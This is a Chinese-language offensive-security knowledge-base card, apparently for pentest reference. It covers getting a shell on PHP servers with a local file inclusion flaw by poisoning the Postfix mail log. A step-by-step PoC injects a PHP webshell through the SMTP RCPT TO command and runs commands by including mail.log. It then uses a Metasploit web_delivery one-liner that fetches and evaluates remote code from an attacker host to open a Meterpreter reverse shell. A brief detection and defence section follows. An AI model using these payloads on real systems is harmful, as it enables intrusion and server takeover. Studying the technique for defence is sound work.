---
id: web-php-file-inclusion-smtp-mail-log-poisoning-rcpt-to-webshell
title: LFI 包含邮件日志 getshell：telnet SMTP 25 在 RCPT TO 写入 <?php system($_GET["c"]); ?>，Postfix 把非法收件地址记入 /var/log/mail.log，再 include 该日志执行（MSF web_delivery 拿会话）
type: scenario
domain: web
path: web/php/file-inclusion
technique: lfi-smtp-mail-log-poisoning-rcpt-to
tags:
- php
- lfi
- file-inclusion
- log-poisoning
- smtp
- postfix
- mail-log
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1375
  verified_at: '2026-12-18T19:04:34+08:00'
  notes: 已对照原文与关键截图（telnet RCPT TO 501、mail.log 执行、MSF web_delivery lport 8888 与 payload URL）核对；与 access-log-poisoning 卡比对为不同日志通道/投毒点，非重复；无版本声明未填 affected_versions
url: /docs/web/php/file-inclusion/web-php-file-inclusion-smtp-mail-log-poisoning-rcpt-to-webshell/
draft: false
kb_aliases:
- SMTP 日志投毒
- 邮件日志包含 getshell
- mail.log 投毒
- LFI 包含 mail.log
- Postfix 日志投毒
- RCPT TO PHP 注入
- SMTP log poisoning LFI
- lfi mail.log RCE
---

## 一句话结论

存在可读 `/var/log/mail.log` 的 LFI 且目标开放 SMTP（25）时，telnet 连 25 端口，用 `MAIL FROM:<...>`、`RCPT TO:<?php system($_GET['c']); ?>` 把 PHP 代码作为收件人地址发给 Postfix——即使回 `501 5.1.3 Bad recipient address syntax`，Postfix 仍把该非法地址写进 `/var/log/mail.log`（日志投毒）；随后请求 `lfi.php?file=/var/log/mail.log&c=ifconfig`，`include` 把 mail.log 当 PHP 模板解析并执行 `system($_GET['c'])`，命令输出直接出现在页面源码里；把 `c` 换成 MSF web_delivery 生成的 `php -d allow_url_fopen=true -r "eval(file_get_contents('http://...'));"` 即得 Meterpreter 会话。

## 原理

- **LFI 可读邮件日志**：本地文件包含（如 `lfi.php?file=` 或 DVWA 的 `vulnerabilities/fi/?page=`）能读任意 Web 进程可读的文件，`/var/log/mail.log` 往往在内（本例 LFI 直接读出 mail.log 内容）。
- **SMTP 会话命令必进日志**：Postfix 的 smtpd 会把 RCPT 命令中的非法地址写日志（`warning: Illegal address syntax from unknown[<ip>] in RCPT command: <...>`）；虽然服务器回 501 拒收，但日志已经记下攻击者给的字符串——原文提醒 501 可忽略，因为要的只是“写进日志”。
- **日志成了 PHP 模板**：PHP 的 `include`/`require` 把目标文件按 PHP 模板解析，日志中的纯文本原样输出、`<?php ... ?>` 内的代码被执行。
- **时序**：先通过 SMTP 投毒把 PHP 写进 mail.log，再发第二个请求用 LFI 包含 mail.log；同一请求里日志还没写入。
- **为什么用 mail.log**：访问日志可能受 open_basedir/权限/格式限制，邮件日志是另一条 Web 进程可读、外部可控的日志通道；只要 25 端口开放、Postfix 在跑即可用。

## 触发条件

- 存在 LFI，且 Web 进程对 `/var/log/mail.log`（或其它邮件日志）有读权限。
- 目标开放 SMTP 25 端口（如 `nmap -p25` 显示 `25/tcp open smtp`）。
- 包含点不追加 `.php` 后缀、不拦截日志路径（或可用路径技巧）。

## 利用步骤

1. `nmap -p25 <target>` 确认 25 开放；用 LFI 读 `/var/log/mail.log` 确认可读。
2. `telnet <target> 25`：`MAIL FROM:<a@b.com>`，`RCPT TO:<?php system($_GET['c']); ?>` → 服务器回 501，但 mail.log 已写入。
3. 访问 `http://<target>/lfi/lfi.php?file=/var/log/mail.log&c=ifconfig`，看页面源码：日志行之后出现 ifconfig 输出（`system($_GET['c'])` 已执行）。
4. 生成反弹 shell：`msfconsole` → `use exploit/multi/script/web_delivery`、`set target 1`、`set payload php/meterpreter/reverse_tcp`、`set lhost <attacker>`、`set lport 8888`、`exploit`；把它给出的 `php -d allow_url_fopen=true -r "eval(file_get_contents('http://<attacker>:8080/xxxx'));"` 作为 `c` 参数访问 → `Meterpreter session 1 opened`，`sysinfo` 显示目标为 Linux。

## PoC

```text
# 1) 端口与 LFI
nmap -p25 192.168.1.107
http://192.168.1.107/lfi/lfi.php?file=/var/log/mail.log

# 2) SMTP 日志投毒（telnet）
telnet 192.168.1.107 25
MAIL FROM:<rrajchandel@gmail.com>
RCPT TO:<?php system($_GET['c']); ?>      # 501 5.1.3 Bad recipient address syntax，但已写 mail.log

# 3) 包含 mail.log 触发
http://192.168.1.107/lfi/lfi.php?file=/var/log/mail.log&c=ifconfig
```

```text
msf > use exploit/multi/script/web_delivery
msf > set target 1
msf > set payload php/meterpreter/reverse_tcp
msf > set lhost 192.168.1.109
msf > set lport 8888
msf > exploit
# 将生成的 php -d allow_url_fopen=true -r "eval(file_get_contents('http://...:8080/xxxx'));"
# 作为 c 参数访问 lfi.php?file=/var/log/mail.log&c=<payload>
```

## 变体与关联

- 关联：[[web-php-file-inclusion-access-log-poisoning-webshell]]（访问日志 User-Agent/请求行投毒）、[[web-php-file-inclusion-apache-error-log-request-path-poisoning]]、[[web-php-file-inclusion-php-error-log-poisoning-webshell]]、[[web-php-file-inclusion-session-poisoning-sess-file]]。
- 变体：其它外部可写、Web 可读的日志同样可投毒（SSH auth.log、FTP 日志、Apache error log 等）；SMTP 不可用时换用可读的访问/错误日志。
- 关联：日志投毒成功后也可直接 `system($_GET['c'])` 执行单条命令，或用 MSF web_delivery 换正向/反向会话。

## 检测与防御

- 修复 LFI（输入白名单、禁用路径穿越）；限制 Web 进程对日志文件的读取权限，开启 `open_basedir`。
- 最小化暴露面：禁止不必要地对外开 25 端口；Postfix 对非法 RCPT 地址的日志记录无法仅靠过滤解决，需配合日志监控。
- 监控 mail.log 中出现 `<?php`、`<?=`、`system(`、`eval(` 等 payload；WAF 拦截带 `php://`/日志路径的包含参数。
